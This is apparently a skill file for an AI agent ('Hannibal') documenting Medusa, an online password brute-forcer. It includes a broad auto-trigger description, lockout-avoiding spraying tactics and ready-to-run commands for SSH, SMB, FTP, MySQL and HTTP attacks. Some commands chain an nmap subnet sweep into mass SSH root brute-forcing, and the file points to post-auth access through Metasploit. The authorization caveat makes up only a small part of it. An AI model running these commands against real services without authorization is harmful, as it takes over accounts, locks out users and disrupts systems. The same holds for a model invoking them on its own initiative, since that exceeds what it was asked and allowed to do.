---
name: medusa
description: Use this skill whenever a task involves online password brute-forcing, credential guessing against a live service, password spraying, dictionary attacks on logins (SSH, FTP, RDP, SMB, MySQL/MSSQL/Postgres, Telnet, VNC, HTTP auth, SNMP, POP3/IMAP/SMTP), testing default or weak credentials, parallel multi-host login attacks, or any use of medusa. Trigger on phrases like "brute force the SSH login", "guess the password", "spray credentials", "dictionary attack on FTP/RDP", "test default creds", "try this wordlist against the login", "crack the service login", or any mention of medusa directly — even if the user doesn't name medusa explicitly but the task is online login brute-forcing or credential spraying. (Hydra is the close alternative.)
---

# Medusa

## What It Is

Medusa is a speedy, massively parallel, modular online login brute-forcer. It guesses credentials against live network services via pluggable protocol modules (`-M`), and is optimized for hitting many hosts and many accounts concurrently. It is an **online** attacker (it talks to the live service) — distinct from offline hash crackers like John or Hashcat.

**Check installed:** `medusa -V` (version) — list compiled-in modules with `medusa -d`.
**No root required** for normal use. Privilege is a function of the target service, not the OS. Available modules depend on what Medusa was compiled with — always confirm with `medusa -d`.

---

## How It Works

1. **Pick a module** — `-M <module>` selects the protocol (ssh, ftp, rdp, …).
2. **Define the credential space** — usernames (`-u`/`-U`) × passwords (`-p`/`-P`), optionally plus null/username-equals-password tests (`-e`).
3. **Target hosts** — one (`-h`) or many (`-H`).
4. **Parallel attempts** — Medusa runs `-t` login threads per host across `-T` hosts at once, iterating the credential combinations.
5. **Report hits** — each valid `host:user:password` is printed (and logged with `-O`); `-f`/`-F` stop early on success.

**Default behavior:** Medusa does nothing without a module and a target; it tries every username × every password unless you add `-e` shortcuts or stop-on-success flags. Thread defaults are modest — you raise `-t`/`-T` for speed (carefully, to avoid lockouts).

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `medusa -h <target> -u <user> -P <passlist> -M <module> [options]`.
- **Privileges:** none on the local host. Success depends entirely on the remote service accepting the guessed credentials.
- **Lockout is the dominant risk:** keep `-t` (threads per host) low against account-lockout-enabled services (AD/RDP/SMB). Prefer **password spraying** (one password across many users) over deep per-user brute-force to avoid tripping lockout thresholds. Check the lockout policy first when known.
- **Always log:** use `-O <file>` so the agent parses results from a file, and `-f`/`-F` to stop once a credential is found (saves time and noise).
- **Timeouts:** highly variable — a single user against a small list is seconds; a large user×password matrix across many hosts can run for a long time. Bound it with an outer timeout and scope the wordlists.
- **Exit codes:** `0` on a completed run; non-zero on errors (unknown module, unreachable host, bad arguments). **A `0` exit does NOT mean credentials were found** — parse the output/`-O` log for `ACCOUNT FOUND` / `SUCCESS` lines.
- **Nothing-found vs failure:** completed run with no success lines = no valid creds in the supplied lists, not a tool failure. Connection errors (refused, timeouts, module mismatch) are real failures and print to stderr — distinguish them from "all guesses wrong."
- **Cleanup:** no local artifacts beyond the `-O` log. On the target it generates **many failed-auth events** (very loud in auth logs/SIEM) and may **lock accounts** — that is the lasting side effect to weigh.
- **Chain from/to:** nmap/masscan (find which hosts have the service port open before brute-forcing), and on success → the service client itself (ssh/rdp/mysql) or Metasploit/CrackMapExec for post-auth access. Hydra is the drop-in alternative if a module is missing.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Brute-force one SSH account | `medusa -h <ip> -u root -P rockyou.txt -M ssh -f` |
| Spray one password over many users | `medusa -h <ip> -U users.txt -p 'Winter2025!' -M smbnt -t 1` |
| Multi-host FTP attack | `medusa -H hosts.txt -U users.txt -P pass.txt -M ftp -t 4` |
| Stop at the first valid cred (per host) | add `-f` (per host) or `-F` (globally) |
| Test null / username=password | add `-e ns` |
| Single username + single password (cred check) | `medusa -h <ip> -u admin -p admin -M ssh` |
| Hit a non-default port | add `-n <port>` (and `-s` for SSL where relevant) |
| Save results to a file | add `-O results.log` |
| See module-specific options | `medusa -M <module> -q` |
| List available modules | `medusa -d` |

---

## Core Options

| Flag | Description |
|------|-------------|
| `-h <host>` | Single target host. |
| `-H <file>` | File of target hosts (one per line). |
| `-u <user>` | Single username. |
| `-U <file>` | File of usernames. |
| `-p <pass>` | Single password. |
| `-P <file>` | File of passwords (wordlist). |
| `-C <file>` | Combo file of `host:user:password` entries. |
| `-M <module>` | Protocol module to use (required). |
| `-m <opt>` | Module-specific parameter (repeatable; see `-M <mod> -q`). |
| `-n <port>` | Non-default target port. |
| `-s` | Enable SSL for the connection. |
| `-t <n>` | Parallel login threads **per host**. |
| `-T <n>` | Number of hosts tested **in parallel**. |
| `-e <ns>` | Extra tests: `n` = null password, `s` = password same as username (`ns` = both). |
| `-f` | Stop after the first valid credential **on a host**. |
| `-F` | Stop after the first valid credential **across all hosts**. |
| `-O <file>` | Write results/log to a file. |
| `-b` | Suppress the startup banner. |
| `-v <n>` | Verbosity level. |
| `-w <n>` | Resume from a given position (with prior state). |
| `-d` | List all compiled-in modules. |
| `-q` | With `-M`, show that module's usage/options. |
| `-V` | Print Medusa version. |

---

## Modules (`-M`)

Common protocol modules. **Exact names depend on the build — list yours with `medusa -d`** (note SMB is typically `smbnt`, not `smb`).

| Module | Service / use |
|--------|---------------|
| `ssh` | SSH logins. |
| `ftp` | FTP logins. |
| `telnet` | Telnet logins. |
| `http` | HTTP authentication (Basic/Digest; auth type via `-m`). |
| `web-form` | HTML form-based logins (where compiled in; confirm with `-q`). |
| `smbnt` | SMB / Windows authentication (NTLM). |
| `rdp` | Microsoft RDP (where supported by the build). |
| `vnc` | VNC servers. |
| `mysql` | MySQL databases. |
| `mssql` | Microsoft SQL Server. |
| `postgres` | PostgreSQL databases. |
| `snmp` | SNMP community strings. |
| `pop3` / `imap` / `smtp` | Mail service authentication. |
| `vmauthd`, `rlogin`, `rsh`, `cvs`, `svn`, `nntp`, `wrapper` | Various (build-dependent). |

Inspect a module's required parameters before use:
```bash
medusa -M http -q        # show http module options (e.g. auth type, page)
medusa -M smbnt -q       # show smbnt options
```

---

## Common Commands

```bash
# SSH brute-force, stop on first hit, log results
medusa -h 192.168.1.1 -u root -P /usr/share/wordlists/rockyou.txt -M ssh -f -O ssh.log

# Single-cred check (test one user/pass)
medusa -h 192.168.1.1 -u admin -p admin -M ssh

# Password spray: ONE password across MANY users (lockout-safe, -t 1)
medusa -h 10.0.0.5 -U users.txt -p 'Spring2025!' -M smbnt -t 1 -O spray.log

# Multi-host FTP attack from host + user + pass lists
medusa -H hosts.txt -U users.txt -P pass.txt -M ftp -t 4 -O ftp.log

# Include null-password and username==password tests
medusa -h 192.168.1.1 -U users.txt -P pass.txt -M ssh -e ns

# HTTP basic-auth against a non-default SSL port
medusa -h target.com -n 8443 -s -u admin -P pass.txt -M http -O httpauth.log

# MySQL with stop-on-first-global-success
medusa -h db.internal -u root -P pass.txt -M mysql -F

# Discover available modules on this build
medusa -d

# Two-stage: find open service first, then brute it
nmap -p22 --open 192.168.1.0/24 -oG - | awk '/22\/open/{print $2}' > ssh_hosts.txt
medusa -H ssh_hosts.txt -u root -P rockyou.txt -M ssh -t 2 -f -O ssh_sweep.log
```

---

## Caveats

- **Authorization is mandatory.** Online brute-forcing credentials without explicit written permission is illegal. This is an active attack (ATT&CK T1110 — Brute Force). Stay in scope.
- **Account lockouts.** Aggressive `-t`/`-P` against lockout-enabled services (Active Directory, RDP, SMB) will lock accounts and cause a denial of service. Learn the lockout threshold first; prefer spraying (`-p` single password, `-t 1`) over deep brute-force.
- **Extremely loud.** Every attempt is a failed-auth event — Medusa floods auth logs and SIEM/IDS. Not for stealth phases.
- **Module name drift.** Compiled-in modules and their names vary by build (e.g. `smbnt`, optional `rdp`/`web-form`). Always confirm with `medusa -d` and per-module options with `-M <mod> -q`.
- **`0` exit ≠ success.** A clean exit only means the run finished — you must parse output/`-O` for the `ACCOUNT FOUND`/`SUCCESS` lines to know if any credential worked.
- **Throughput is service-bound.** Rate limiting, tarpits, connection caps, and slow services throttle real speed regardless of `-t`/`-T`; cranking threads too high causes errors and missed hits.
- **Online ≠ offline.** Medusa guesses against the live service; if you obtain hashes instead, crack them offline with John/Hashcat rather than brute-forcing the login.
